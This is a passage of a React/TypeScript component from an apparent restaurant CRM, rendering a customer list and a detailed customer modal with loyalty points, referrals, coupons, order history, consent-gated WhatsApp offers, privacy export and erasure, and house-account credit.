                              key={t}
                              className={`px-2 py-0.5 rounded text-[11px] font-bold ${
                                t === 'VIP'
                                  ? 'bg-amber-100 text-amber-800 font-bold'
                                  : t === 'JAIN'
                                  ? 'bg-emerald-100 text-emerald-800 font-bold'
                                  : t === 'VEGAN'
                                  ? 'bg-teal-100 text-teal-800'
                                  : t === 'CORPORATE'
                                  ? 'bg-blue-100 text-blue-800'
                                  : 'bg-slate-100 text-slate-700'
                              }`}
                            >
                              {t}
                            </span>
                          ))
                        ) : (
                          <span className="text-slate-500 text-[11px]">Standard Guest</span>
                        )}
                      </div>
                      {cust.notes && (
                        <p className="text-[11px] text-slate-500 italic truncate max-w-[180px] mt-1" title={cust.notes}>
                          "{cust.notes}"
                        </p>
                      )}
                    </td>

                    {/* Visits */}
                    <td className="p-3.5 text-center font-mono font-bold text-slate-700">
                      {cust.computedTotalVisits}
                    </td>

                    {/* Lifetime Spend */}
                    <td className="p-3.5 text-right font-mono font-bold text-emerald-700 text-sm">
                      {formatINR(cust.computedTotalSpend)}
                    </td>

                    {/* Avg Order */}
                    <td className="p-3.5 text-right font-mono font-semibold text-slate-700">
                      {formatINR(cust.computedAvgOrderValue)}
                    </td>

                    {/* Loyalty Points with Quick Add */}
                    <td className="p-3.5" onClick={(e) => e.stopPropagation()}>
                      <div className="flex items-center gap-1.5">
                        {(() => {
                          const tier = CustomerRepository.getTierForAccount(cust);
                          return tier ? (
                            <span
                              className="font-bold px-1.5 py-0.5 rounded-lg text-[11px] border shrink-0"
                              style={{ color: tier.colorHex, borderColor: tier.colorHex, background: `${tier.colorHex}14` }}
                              title={`${tier.name} tier — ${tier.pointsMultiplier}x points`}
                            >
                              {tier.name}
                            </span>
                          ) : null;
                        })()}
                        <span className="font-mono font-bold text-amber-700 bg-amber-50 border border-amber-200 px-2 py-0.5 rounded-lg text-xs">
                          {cust.loyaltyPoints || 0}
                        </span>
                        <button
                          onClick={() => handleQuickAwardPoints(cust.phone, 50, cust.name || 'Guest')}
                          className="px-1.5 py-0.5 bg-amber-100 hover:bg-amber-200 text-amber-900 font-bold rounded text-[11px] transition-colors"
                          title="Award 50 Bonus Points"
                        >
                          +50
                        </button>
                      </div>
                    </td>

                    {/* Last Visit */}
                    <td className="p-3.5 text-slate-500 font-mono text-[11px]">
                      {cust.computedLastVisit ? formatDate(cust.computedLastVisit) : 'New Guest'}
                    </td>

                    {/* Actions */}
                    <td className="p-3.5 text-right" onClick={(e) => e.stopPropagation()}>
                      <div className="flex items-center justify-end gap-1.5">
                        <button
                          onClick={() => {
                            const msg = `Namaste ${cust.name || 'Guest'}! Greetings from ${db.restaurant?.name || 'JAMANVAAR'}. You currently have ${cust.loyaltyPoints || 0} loyalty points redeemable on your next dining experience with us!`;
                            handleSendWhatsApp(cust.phone, cust.name || 'Guest', msg);
                          }}
                          title="Send WhatsApp Greeting"
                          className="p-1.5 bg-emerald-50 hover:bg-emerald-100 text-emerald-700 border border-emerald-200 rounded-lg transition-colors"
                        >
                          <MessageSquare className="w-3.5 h-3.5" />
                        </button>

                        {/* Owner audit (shared defect #4, touch targets): matching the same
                            min-w-11 min-h-11 standard StaffRolesModule.tsx's table-row actions
                            already use, below the 44px minimum used elsewhere in the app. */}
                        <button
                          onClick={() => onOpenEditModal(cust)}
                          title="Edit Customer Profile"
                          className="min-w-11 min-h-11 flex items-center justify-center text-slate-600 hover:text-brand hover:bg-slate-100 rounded-lg transition-colors"
                        >
                          <Edit2 className="w-3.5 h-3.5" />
                        </button>

                        <button
                          onClick={() => handleDeleteCustomer(cust)}
                          title="Delete Profile"
                          className="min-w-11 min-h-11 flex items-center justify-center text-rose-500 hover:text-rose-700 hover:bg-rose-50 rounded-lg transition-colors"
                        >
                          <Trash2 className="w-3.5 h-3.5" />
                        </button>

                        <button
                          onClick={() => setDetailCustomer(cust)}
                          className="min-h-11 px-2.5 py-1 bg-jaman-navy hover:bg-jaman-darkBorder text-white font-bold rounded-lg text-xs transition-colors"
                        >
                          360
                        </button>
                      </div>
                    </td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        </div>
      )}

      {/* ========================================================================= */}
      {/* 6. CUSTOMER 360 COMPREHENSIVE DRILLDOWN MODAL */}
      {/* ========================================================================= */}
      {detailCustomer && (
        <ModalBackdrop className="flex items-center justify-center p-4">
          <div className="bg-white w-full max-w-3xl rounded-2xl shadow-2xl border border-slate-200 overflow-hidden flex flex-col max-h-[92vh] animate-in fade-in zoom-in-95">
            
            {/* Header */}
            <div className="p-5 bg-jaman-navy text-white flex items-center justify-between">
              <div className="flex items-center gap-3">
                <div className="w-12 h-12 rounded-2xl bg-white/10 flex items-center justify-center font-bold text-lg text-brand">
                  {detailCustomer.name ? detailCustomer.name[0].toUpperCase() : 'G'}
                </div>
                <div>
                  <div className="flex items-center gap-2">
                    <h3 className="font-bold text-lg">{detailCustomer.name || 'Valued Guest'}</h3>
                    {detailCustomer.tags?.map((t) => (
                      <span key={t} className="bg-brand text-white font-mono font-bold text-[11px] px-2 py-0.5 rounded">
                        {t}
                      </span>
                    ))}
                  </div>
                  <p className="text-xs text-slate-300">
                    {detailCustomer.phone} {detailCustomer.email ? `• ${detailCustomer.email}` : ''}
                  </p>
                </div>
              </div>

              <button
                onClick={() => setDetailCustomer(null)}
                className="p-1.5 bg-white/10 hover:bg-white/20 rounded-xl text-white transition-colors"
              >
                <X className="w-5 h-5" />
              </button>
            </div>

            {/* Modal Body */}
            <div className="flex-1 overflow-y-auto p-5 space-y-5 text-xs">
              
              {/* 4 Financial Highlight Cards */}
              <div className="grid grid-cols-2 sm:grid-cols-4 gap-3 text-center">
                <div className="bg-jaman-cream p-3 rounded-2xl border border-slate-200">
                  <span className="text-[11px] text-slate-500 font-bold uppercase block">Lifetime Spend</span>
                  <strong className="text-base font-mono font-bold text-emerald-700">
                    {formatINR((detailCustomer as any).computedTotalSpend || detailCustomer.totalSpend || 0)}
                  </strong>
                </div>
                <div className="bg-jaman-cream p-3 rounded-2xl border border-slate-200">
                  <span className="text-[11px] text-slate-500 font-bold uppercase block">Visits / Orders</span>
                  <strong className="text-base font-mono font-bold text-jaman-navy">
                    {(detailCustomer as any).computedTotalVisits || detailCustomer.totalVisits || 0} visits
                  </strong>
                </div>
                <div className="bg-jaman-cream p-3 rounded-2xl border border-slate-200">
                  <span className="text-[11px] text-slate-500 font-bold uppercase block">Average Order</span>
                  <strong className="text-base font-mono font-bold text-blue-700">
                    {formatINR((detailCustomer as any).computedAvgOrderValue || 0)}
                  </strong>
                </div>
                <div className="bg-jaman-cream p-3 rounded-2xl border border-amber-200 bg-amber-50/50">
                  <span className="text-[11px] text-amber-800 font-bold uppercase block">Loyalty Balance</span>
                  <strong className="text-base font-mono font-bold text-amber-900">
                    {detailCustomer.loyaltyPoints || 0} Pts
                  </strong>
                </div>
              </div>

              {/* Personal Details & Preferences Grid */}
              <div className="bg-jaman-cream p-4 rounded-2xl border border-jaman-border grid grid-cols-1 sm:grid-cols-2 gap-3">
                <div>
                  <span className="text-[11px] text-slate-500 font-bold block uppercase">Delivery / Home Address:</span>
                  <p className="font-medium text-jaman-navy mt-0.5">{detailCustomer.address || 'No physical address recorded.'}</p>
                </div>

                <div>
                  <span className="text-[11px] text-slate-500 font-bold block uppercase">Celebration Dates:</span>
                  <div className="flex gap-4 font-mono font-bold text-slate-700 mt-0.5">
                    <span>Birthday: {detailCustomer.dob ? formatDate(detailCustomer.dob) : 'Not set'}</span>
                    <span>Anniv: {detailCustomer.anniversary ? formatDate(detailCustomer.anniversary) : 'Not set'}</span>
                  </div>
                </div>

                <div className="sm:col-span-2 pt-2 border-t border-slate-200">
                  <span className="text-[11px] text-slate-500 font-bold block uppercase">Special Notes & Dietary Instructions:</span>
                  <p className="text-slate-700 font-medium mt-0.5 italic">
                    "{detailCustomer.notes || 'No special dietary instructions.'}"
                  </p>
                </div>
              </div>

              {/* Follow-up Log: a dated, attributed history (who said what, and when) -- distinct
                  from the single Notes field above, which has no history at all. */}
              <div className="space-y-2">
                <h4 className="font-bold text-xs text-jaman-navy uppercase tracking-wide">Follow-up Log</h4>
                <div className="flex gap-2">
                  <input
                    value={followupDraft}
                    onChange={(e) => setFollowupDraft(e.target.value)}
                    placeholder="e.g. Called about last week's refund — satisfied with resolution."
                    className="flex-1 bg-jaman-cream border border-jaman-border rounded-xl px-3 py-2 text-xs"
                  />
                  <button
                    onClick={() => {
                      if (!followupDraft.trim()) return;
                      CustomerRepository.addFollowup(detailCustomer.phone, followupDraft.trim(), getCurrentAdminName(), db.outlet?.id ?? null);
                      setFollowupDraft('');
                      onCustomerUpdated();
                      const updated = CustomerRepository.getByPhone(detailCustomer.phone);
                      if (updated) setDetailCustomer(updated);
                    }}
                    className="px-3 py-2 bg-jaman-navy hover:bg-jaman-darkBorder text-white font-bold text-xs rounded-xl shrink-0"
                  >
                    Add Note
                  </button>
                </div>
                {(detailCustomer.followups?.length ?? 0) === 0 ? (
                  <p className="text-[11px] text-slate-500">No follow-ups logged yet.</p>
                ) : (
                  <div className="space-y-1.5 max-h-40 overflow-y-auto">
                    {[...(detailCustomer.followups ?? [])].reverse().map((f) => (
                      <div key={f.id} className="bg-jaman-cream border border-jaman-border rounded-xl px-3 py-2 text-xs">
                        <div className="flex items-center justify-between text-[11px] text-slate-500 font-bold">
                          <span>{f.actorId}</span>
                          <span>{formatDate(f.at)} {formatTime(f.at)}</span>
                        </div>
                        <p className="text-slate-700 mt-0.5">{f.note}</p>
                      </div>
                    ))}
                  </div>
                )}
              </div>

              {/* Referral Program: a stable code this customer can share, and who they've already
                  brought in. Bonuses themselves are paid automatically (CustomerRepository.earnPointsForOrder
                  → payReferralBonus) on the referred customer's first completed order — nothing to
                  trigger from here. */}
              <div className="p-4 rounded-2xl border border-violet-200 bg-violet-50/60 space-y-2">
                <h4 className="font-bold text-xs text-violet-950 flex items-center gap-1.5">
                  <Layers className="w-4 h-4 text-violet-600" />
                  <span>Referral Program</span>
                </h4>
                <div className="flex flex-wrap items-center gap-2">
                  <span className="text-[11px] text-violet-800">Their referral code:</span>
                  {detailCustomer.referralCode ? (
                    <code className="px-2 py-1 bg-white border border-violet-200 rounded-lg font-mono font-bold text-violet-900 text-xs">{detailCustomer.referralCode}</code>
                  ) : (
                    <button
                      onClick={() => {
                        CustomerRepository.getOrCreateReferralCode(detailCustomer.phone);
                        onCustomerUpdated();
                        const updated = CustomerRepository.getByPhone(detailCustomer.phone);
                        if (updated) setDetailCustomer(updated);
                      }}
                      className="px-2.5 py-1 bg-violet-700 hover:bg-violet-800 text-white font-bold text-[11px] rounded-lg"
                    >
                      Generate code
                    </button>
                  )}
                  {detailCustomer.referredByCode && (
                    <span className="text-[11px] text-violet-800">· Referred by code <code className="font-mono font-bold">{detailCustomer.referredByCode}</code>{detailCustomer.referralBonusPaidAt ? ' (bonus paid)' : ' (bonus pending first order)'}</span>
                  )}
                </div>
                {(() => {
                  const referrals = CustomerRepository.getReferrals(detailCustomer.phone);
                  if (referrals.length === 0) return <p className="text-[11px] text-violet-700">Hasn't referred anyone yet.</p>;
                  return (
                    <div className="space-y-1">
                      <span className="text-[11px] text-violet-800 font-bold">Referred {referrals.length} customer{referrals.length === 1 ? '' : 's'}:</span>
                      {referrals.map((r) => (
                        <div key={r.phone} className="text-[11px] text-violet-900 flex items-center justify-between bg-white/70 border border-violet-100 rounded-lg px-2 py-1">
                          <span>{r.name} ({r.phone})</span>
                          <span className="font-bold">{r.referralBonusPaidAt ? 'Bonus paid' : 'Awaiting first order'}</span>
                        </div>
                      ))}
                    </div>
                  );
                })()}
              </div>

              {/* Coupons made for this guest (Offers & Coupons, "Only for one customer"): copy to send, the counter offers them on the bill */}
              {(() => {
                const theirs = CouponRepository.forCustomer(detailCustomer.phone);
                return (
                  <div className="p-4 rounded-2xl border border-emerald-200 bg-emerald-50/60" data-testid="crm-customer-coupons">
                    <h4 className="font-bold text-xs text-emerald-950">Coupons for this customer ({theirs.length})</h4>
                    {theirs.length === 0 ? (
                      <p className="text-[11px] text-emerald-800 mt-1">None yet. In Offers &amp; Coupons, enter this customer&apos;s number under &quot;Only for one customer&quot;.</p>
                    ) : (
                      <div className="flex flex-wrap gap-2 mt-2">
                        {theirs.map((c) => (
                          <span key={c.id} className="flex items-center gap-1.5 bg-white border border-emerald-200 rounded-xl px-2.5 py-1">
                            <code className="font-mono font-bold text-xs text-emerald-900">{c.code}</code>
                            <span className="text-[11px] text-emerald-800">{c.discountType === 'PERCENTAGE' ? `${c.discountValue}% off` : `${formatINR(c.discountValue)} off`}</span>
                            <button type="button" aria-label={`Copy coupon code ${c.code}`} onClick={() => { void navigator.clipboard?.writeText(c.code).then(() => showToast(`Copied ${c.code}`), () => showToast(`Could not copy. The code is ${c.code}`)); }} className="text-[11px] font-bold text-emerald-900 underline">Copy</button>
                          </span>
                        ))}
                      </div>
                    )}
                  </div>
                );
              })()}

              {/* Loyalty Reward Points Ledger & Manager */}
              <div className="p-4 rounded-2xl border border-amber-200 bg-amber-50/60 flex flex-col sm:flex-row sm:items-center justify-between gap-3">
                <div>
                  <h4 className="font-bold text-xs text-amber-950 flex items-center gap-1.5">
                    <Award className="w-4 h-4 text-amber-600" />
                    <span>Loyalty Points Management (Rewards Catalog)</span>
                  </h4>
                  <p className="text-[11px] text-amber-800 mt-0.5">
                    Current Redeemable Balance: <strong>{detailCustomer.loyaltyPoints || 0} Points</strong>
                  </p>
                </div>

                <div className="flex items-center gap-2">
                  <input
                    type="number"
                    value={pointsAdjustInput}
                    onChange={(e) => setPointsAdjustInput(e.target.value)}
                    className="w-20 bg-white border border-amber-300 rounded-xl px-2.5 py-1.5 text-xs font-mono font-bold text-center"
                    placeholder="50"
                  />
                  <button
                    onClick={() => handleAdjustPointsInDetail(true)}
                    className="px-3 py-1.5 bg-emerald-600 hover:bg-emerald-700 text-white font-bold rounded-xl text-xs shadow-xs"
                  >
                    + Add Points
                  </button>
                  <button
                    onClick={() => handleAdjustPointsInDetail(false)}
                    className="px-3 py-1.5 bg-amber-600 hover:bg-amber-700 text-white font-bold rounded-xl text-xs shadow-xs"
                  >
                    - Redeem
                  </button>
                </div>
              </div>

              {/* Rewards Catalog Redemption — replaces the flat "1 pt = ₹1"
                  assumption above with real, named rewards. */}
              {(() => {
                const rewards = CustomerRepository.getRewards().filter((r) => r.isActive);
                if (rewards.length === 0) return null;
                return (
                  <div className="space-y-2">
                    <h4 className="font-bold text-xs text-jaman-navy uppercase tracking-wide">Redeem a Reward (Manual Fulfilment)</h4>
                    <p className="text-[11px] text-slate-500">
                      This only deducts points — it does not apply a bill discount. Use this when you've already handed the
                      customer something in exchange (e.g. a free item given at the counter), and record what that was.
                    </p>
                    <div className="grid grid-cols-1 sm:grid-cols-2 gap-2">
                      {rewards.map((reward) => {
                        const canAfford = (detailCustomer.loyaltyPoints || 0) >= reward.pointsCost;
                        return (
                          <div key={reward.id} className="p-3 bg-jaman-cream border border-jaman-border rounded-xl flex items-center justify-between gap-2">
                            <div className="min-w-0">
                              <div className="font-bold text-jaman-navy truncate">{reward.name}</div>
                              <div className="text-[11px] text-slate-500 truncate">{reward.description}</div>
                            </div>
                            <button
                              onClick={() => { setPendingRedemption({ id: reward.id, name: reward.name, pointsCost: reward.pointsCost }); setRedemptionNote(''); }}
                              disabled={!canAfford}
                              className={`shrink-0 px-2.5 py-1.5 rounded-lg text-[11px] font-bold ${
                                canAfford
                                  ? 'bg-amber-600 hover:bg-amber-700 text-white cursor-pointer'
                                  : 'bg-slate-100 text-slate-500 cursor-not-allowed'
                              }`}
                            >
                              {reward.pointsCost} pts
                            </button>
                          </div>
                        );
                      })}
                    </div>
                    {pendingRedemption && (
                      <div className="p-3 bg-amber-50 border border-amber-200 rounded-xl space-y-2">
                        <p className="text-xs font-bold text-jaman-navy">
                          Fulfilling "{pendingRedemption.name}" for {pendingRedemption.pointsCost} pts
                        </p>
                        <input
                          autoFocus
                          type="text"
                          value={redemptionNote}
                          onChange={(e) => setRedemptionNote(e.target.value)}
                          placeholder="What did you actually give the customer? (required)"
                          className="w-full px-2.5 py-1.5 rounded-lg border border-jaman-border text-xs"
                        />
                        <div className="flex gap-2">
                          <button
                            onClick={() => handleRedeemReward(pendingRedemption.id, pendingRedemption.name, pendingRedemption.pointsCost)}
                            disabled={!redemptionNote.trim()}
                            className="px-3 py-1.5 rounded-lg text-[11px] font-bold bg-amber-600 hover:bg-amber-700 text-white disabled:bg-slate-200 disabled:text-slate-400 disabled:cursor-not-allowed"
                          >
                            Confirm fulfilment
                          </button>
                          <button
                            onClick={() => { setPendingRedemption(null); setRedemptionNote(''); }}
                            className="px-3 py-1.5 rounded-lg text-[11px] font-bold bg-white border border-jaman-border text-slate-600"
                          >
                            Cancel
                          </button>
                        </div>
                      </div>
                    )}
                  </div>
                );
              })()}

              {/* Complete Order History for this Customer */}
              <div className="space-y-2">
                <div className="flex items-center justify-between">
                  <h4 className="font-bold text-xs text-jaman-navy uppercase tracking-wide flex items-center gap-1.5">
                    <ShoppingBag className="w-3.5 h-3.5 text-slate-500" />
                    <span>Lifetime Order & Bill History ({(detailCustomer as any).orders?.length || 0} Orders)</span>
                  </h4>
                </div>

                {!(detailCustomer as any).orders || (detailCustomer as any).orders.length === 0 ? (
                  <div className="bg-jaman-cream p-4 rounded-2xl text-center text-slate-500 font-medium">
                    No previous order bills recorded for this mobile number yet.
                  </div>
                ) : (
                  <div className="border border-slate-200 rounded-2xl overflow-hidden">
                    <table className="w-full text-left text-xs">
                      <thead className="bg-jaman-cream border-b border-slate-200 font-bold text-slate-500 uppercase">
                        <tr>
                          <th className="p-2.5">Invoice #</th>
                          <th className="p-2.5">Date & Time</th>
                          <th className="p-2.5">Type / Table</th>
                          <th className="p-2.5">Items</th>
                          <th className="p-2.5">Tender</th>
                          <th className="p-2.5 text-right">Amount</th>
                        </tr>
                      </thead>
                      <tbody className="divide-y divide-slate-100 font-medium">
                        {(detailCustomer as any).orders.map((ord: Order) => (
                          <tr key={ord.id} className="hover:bg-slate-50">
                            <td className="p-2.5 font-mono font-bold text-jaman-navy">#{ord.orderNumber}</td>
                            <td className="p-2.5 text-slate-500 font-mono text-[11px]">
                              {formatDate(ord.createdAt)} {formatTime(ord.createdAt)}
                            </td>
                            <td className="p-2.5">
                              {ord.orderType} {ord.tableNumber ? `(T-${ord.tableNumber})` : ''}
                            </td>
                            <td className="p-2.5 text-slate-600">{ord.items.length} dishes</td>
                            <td className="p-2.5">
                              <span className="px-2 py-0.5 rounded font-bold text-[11px] bg-slate-100 uppercase">
                                {ord.paymentMethod}
                              </span>
                            </td>
                            <td className="p-2.5 text-right font-mono font-bold text-emerald-700">
                              {formatINR(ord.totalAmount)}
                            </td>
                          </tr>
                        ))}
                      </tbody>
                    </table>
                  </div>
                )}
              </div>

              {/* C-09 (DPDP): a data-access request and an erasure request */}
              <div className="flex flex-wrap items-center gap-2 text-xs" data-testid="customer-privacy">
                <span className="font-bold text-slate-500 uppercase">Privacy</span>
                <button type="button" className="rounded-lg border border-jaman-border px-3 py-1.5 font-bold text-jaman-navy" onClick={() => {
                  const data = CustomerRepository.exportCustomerData(detailCustomer.phone);
                  if (!data) return;
                  const url = URL.createObjectURL(new Blob([JSON.stringify(data, null, 2)], { type: 'application/json' }));
                  const a = document.createElement('a'); a.href = url; a.download = `customer-data-${detailCustomer.phone.slice(-4)}.json`; document.body.appendChild(a); a.click(); a.remove();
                  AuditRepository.log({ action: 'CUSTOMER_DATA_EXPORTED', category: 'CUSTOMER', details: `Exported the data held for ••••${detailCustomer.phone.slice(-4)} on request`, username: getCurrentAdminName() });
                  showToast('Customer data downloaded');
                }}>Export their data</button>
                <button type="button" className="rounded-lg border border-rose-200 px-3 py-1.5 font-bold text-rose-700" onClick={() => {
                  const target = detailCustomer;
                  const run = async () => {
                    try {
                      const cloud = await eraseCloudCustomer(target.phone);
                      const local = CustomerRepository.eraseCustomer(target.phone, getCurrentAdminName());
                      setDetailCustomer(null);
                      onCustomerUpdated();
                      showToast(`Erased. Identity removed from ${Math.max(cloud.ordersScrubbed, local.ordersScrubbed)} order(s); bill amounts are kept.`);
                    } catch (e) {
                      showToast(e instanceof Error ? `Could not erase: ${e.message}` : 'Could not erase. The owner must be signed in and online.');
                    }
                  };
                  const message = `Erase ${target.name || target.phone} on their request? Their profile, points and notes are deleted on every device, and their name and number are removed from past bills (the amounts stay for your accounts). This cannot be undone. Owner only; needs internet.`;
                  if (onRequestConfirm) onRequestConfirm({ isOpen: true, title: 'Erase customer data', message, confirmText: 'Erase permanently', isDanger: true, onConfirm: () => { void run(); } });
                  else if (window.confirm(message)) void run();
                }}>Erase on request</button>
              </div>

              {/* C-04 House Account: what this customer owes, their limit, and settlements */}
              <HouseAccountSection phone={detailCustomer.phone} showToast={showToast} onChanged={() => { onCustomerUpdated(); const u = CustomerRepository.getByPhone(detailCustomer.phone); if (u) setDetailCustomer({ ...u }); }} />

              {/* Complaint History — reads from ComplaintRepository.forCustomer; full workflow
                  (assign/resolve) lives in the Complaints panel, opened from the toolbar above. */}
              {(() => {
                const customerComplaints = ComplaintRepository.forCustomer(detailCustomer.phone);
                if (customerComplaints.length === 0) return null;
                const openCount = customerComplaints.filter((c) => c.status !== 'RESOLVED' && c.status !== 'CLOSED').length;
                return (
                  <div className="space-y-2">
                    <h4 className="font-bold text-xs text-jaman-navy uppercase tracking-wide flex items-center gap-1.5">
                      <span>Complaint History ({customerComplaints.length}{openCount > 0 ? `, ${openCount} open` : ''})</span>
                    </h4>
                    <div className="space-y-1.5">
                      {customerComplaints.slice(0, 5).map((c) => (
                        <div key={c.id} className="flex items-center justify-between gap-2 bg-jaman-cream border border-jaman-border rounded-xl px-3 py-2">
                          <span className="text-[11px] font-mono text-slate-500">CMP-{String(c.number).padStart(4, '0')}</span>
                          <span className="text-xs text-slate-700 truncate flex-1 mx-2">{c.description}</span>
                          <span className="text-[11px] font-bold px-2 py-0.5 rounded-full bg-white border border-jaman-border">{c.status.replace(/_/g, ' ')}</span>
                        </div>
                      ))}
                    </div>
                  </div>
                );
              })()}

              {/* Automated WhatsApp Campaigns Strip */}
              <div className="bg-jaman-cream p-4 rounded-2xl border border-slate-200 space-y-2">
                <span className="text-[11px] font-bold uppercase text-slate-500 block">
                  INSTANT WHATSAPP MARKETING CAMPAIGNS:
                </span>
                <div className="flex flex-wrap gap-2">
                  <button
                    onClick={() => {
                      const msg = `Dear ${detailCustomer.name || 'Guest'}, happy birthday from team ${db.restaurant?.name || 'JAMANVAAR'}! 🎂 Enjoy a complimentary chef special dessert or 15% discount on your dine-in bill today!`;
                      handleSendWhatsApp(detailCustomer.phone, detailCustomer.name || 'Guest', msg);
                    }}
                    disabled={detailCustomer.marketingConsent?.whatsapp !== true}
                    title={detailCustomer.marketingConsent?.whatsapp === true ? undefined : 'This guest has not agreed to WhatsApp offers'}
                    className="px-3 py-1.5 bg-white border border-slate-300 hover:bg-emerald-50 hover:border-emerald-400 text-jaman-navy font-bold rounded-xl text-xs flex items-center gap-1.5 transition-all disabled:opacity-50 disabled:cursor-not-allowed"
                  >
                    <span>Birthday 15% Offer</span>
                  </button>

                  <button
                    onClick={() => {
                      const msg = `Dear ${detailCustomer.name || 'Guest'}, thank you for dining with us! We have credited loyalty reward points to your phone ${detailCustomer.phone}. Current Balance: ${detailCustomer.loyaltyPoints || 0} Pts!`;
                      handleSendWhatsApp(detailCustomer.phone, detailCustomer.name || 'Guest', msg);
                    }}
                    className="px-3 py-1.5 bg-white border border-slate-300 hover:bg-emerald-50 hover:border-emerald-400 text-jaman-navy font-bold rounded-xl text-xs flex items-center gap-1.5 transition-all"
                  >
                    <span>Points Balance Notification</span>
                  </button>

                  <button
                    onClick={() => {
                      const msg = `Dear ${detailCustomer.name || 'Guest'}, we missed you at ${db.restaurant?.name || 'JAMANVAAR'}! Reserve your favorite table this weekend and savor our signature dishes.`;
                      handleSendWhatsApp(detailCustomer.phone, detailCustomer.name || 'Guest', msg);
                    }}
                    disabled={detailCustomer.marketingConsent?.whatsapp !== true}
                    title={detailCustomer.marketingConsent?.whatsapp === true ? undefined : 'This guest has not agreed to WhatsApp offers'}
                    className="px-3 py-1.5 bg-white border border-slate-300 hover:bg-emerald-50 hover:border-emerald-400 text-jaman-navy font-bold rounded-xl text-xs flex items-center gap-1.5 transition-all disabled:opacity-50 disabled:cursor-not-allowed"
                  >
                    <span>We Miss You Re-engagement</span>
                  </button>
                </div>
              </div>

            </div>

            {/* Modal Actions Footer */}
            <div className="p-4 bg-jaman-cream border-t border-slate-200 flex justify-between items-center">
              <div className="flex gap-2">
                <button
                  onClick={() => {
                    onOpenEditModal(detailCustomer);
                    setDetailCustomer(null);
                  }}
                  className="min-h-11 px-4 py-2 bg-white border border-slate-300 hover:bg-slate-100 text-jaman-navy font-bold text-xs rounded-xl flex items-center gap-1.5"
                >
                  <Edit2 className="w-3.5 h-3.5 text-slate-500" />
                  <span>Edit Full Profile</span>
                </button>
                <button
                  onClick={() => handleDeleteCustomer(detailCustomer)}
                  className="min-h-11 px-4 py-2 bg-white border border-rose-200 hover:bg-rose-50 text-rose-600 font-bold text-xs rounded-xl flex items-center gap-1.5"
                >
                  <Trash2 className="w-3.5 h-3.5" />
                  <span>Delete Customer</span>
                </button>
              </div>

              <button
                onClick={() => setDetailCustomer(null)}
                className="px-4 py-2 bg-jaman-navy hover:bg-jaman-darkBorder text-white font-bold text-xs rounded-xl"
              >
                Close
              </button>
            </div>

          </div>
        </ModalBackdrop>
      )}

      <LoyaltyProgramModal
        isOpen={isLoyaltyModalOpen}
        onClose={() => setIsLoyaltyModalOpen(false)}
        showToast={showToast}
      />

      <MarketingCampaignsModal
        isOpen={isMarketingModalOpen}
        onClose={() => setIsMarketingModalOpen(false)}
        showToast={showToast}
      />

      {isDuplicateModalOpen && (
        <CustomerDuplicateModal
          onClose={() => { setIsDuplicateModalOpen(false); onCustomerUpdated(); }}
        />
      )}

      <ComplaintsModal
        isOpen={isComplaintsModalOpen}
        onClose={() => setIsComplaintsModalOpen(false)}
        showToast={showToast}
      />

      <SegmentBuilderModal
        isOpen={isSegmentsModalOpen}
        onClose={() => setIsSegmentsModalOpen(false)}
        showToast={showToast}
      />

      <CustomerImportModal
        isOpen={isImportModalOpen}
        onClose={() => setIsImportModalOpen(false)}
        onImported={onCustomerUpdated}
        showToast={showToast}
      />

      <CrmReportsModal
        isOpen={isReportsModalOpen}
        onClose={() => setIsReportsModalOpen(false)}
        customers={customers}
        orders={orders}
      />

    </div>
  );
};

/** C-04: House Account (customer credit) for one customer. */
const HouseAccountSection: React.FC<{ phone: string; showToast: (m: string) => void; onChanged: () => void }> = ({ phone, showToast, onChanged }) => {
  const balance = CustomerCreditRepository.getBalance(phone);
  const statement = CustomerCreditRepository.getStatement(phone);
  const account = CustomerRepository.getByPhone(phone);
  const [amount, setAmount] = useState('');
  const [method, setMethod] = useState<'CASH' | 'UPI' | 'CARD' | 'BANK' | 'CHEQUE' | 'OTHER'>('UPI');
  const [reference, setReference] = useState('');
  const [limit, setLimit] = useState(account?.creditLimit !== undefined ? String(account.creditLimit) : '');
  const [error, setError] = useState('');
  if (balance.charged === 0 && account?.creditLimit === undefined && statement.length === 0) {
    return (
      <div className="rounded-2xl border border-jaman-border p-3 text-xs flex flex-wrap items-center gap-2" data-testid="house-account">
        <span className="font-bold text-jaman-navy">House Account</span><span className="text-slate-500">No credit bills. Set a limit to allow (and cap) credit at the counter:</span>
        <input aria-label="Credit limit" className="w-28 px-2 py-1 border border-jaman-border rounded-lg" type="number" min="0" placeholder="No limit" value={limit} onChange={(e) => setLimit(e.target.value)} />
        <button type="button" className="font-bold text-jaman-navy underline" onClick={() => { CustomerRepository.updateCustomer(phone, { creditLimit: limit === '' ? undefined : Math.max(0, Number(limit) || 0) }); onChanged(); showToast('Credit limit saved'); }}>Save limit</button>
      </div>
    );
  }
  const pay = () => {
    setError('');
    try {
      const p = CustomerCreditRepository.recordPayment({ phone, amount: Number(amount), method, reference, receivedBy: getCurrentAdminName() });
      showToast(`Recorded ${formatINR(p.amount)} received`);
      setAmount(''); setReference('');
      onChanged();
    } catch (e) {
      setError(e instanceof Error ? e.message : 'Could not record the payment');
    }
  };
  return (
    <div className="rounded-2xl border border-jaman-border p-3 space-y-2 text-xs" data-testid="house-account">
      <div className="flex flex-wrap items-center justify-between gap-2">
        <span className="font-bold text-jaman-navy text-sm">House Account</span>
        <span>Billed {formatINR(balance.charged)} · Paid {formatINR(balance.settled)} · <strong className={balance.outstanding > 0 ? 'text-rose-700' : 'text-emerald-700'} data-testid="house-account-due">Due {formatINR(balance.outstanding)}</strong></span>
      </div>
      <div className="flex flex-wrap items-center gap-2">
        <span>Credit limit ₹</span>
        <input aria-label="Credit limit" className="w-28 px-2 py-1 border border-jaman-border rounded-lg" type="number" min="0" placeholder="No limit" value={limit} onChange={(e) => setLimit(e.target.value)} />
        <button type="button" className="font-bold text-jaman-navy underline" onClick={() => { CustomerRepository.updateCustomer(phone, { creditLimit: limit === '' ? undefined : Math.max(0, Number(limit) || 0) }); onChanged(); showToast('Credit limit saved'); }}>Save limit</button>
      </div>
      {balance.outstanding > 0 && (
        <div className="flex flex-wrap items-center gap-2">
          <input aria-label="Amount received" className="w-28 px-2 py-1 border border-jaman-border rounded-lg" type="number" min="0" placeholder="Amount ₹" value={amount} onChange={(e) => setAmount(e.target.value)} />
          <select aria-label="Received by" className="px-2 py-1 border border-jaman-border rounded-lg" value={method} onChange={(e) => setMethod(e.target.value as typeof method)}>
            {['UPI', 'CASH', 'CARD', 'BANK', 'CHEQUE', 'OTHER'].map((m) => <option key={m} value={m}>{m}</option>)}
          </select>
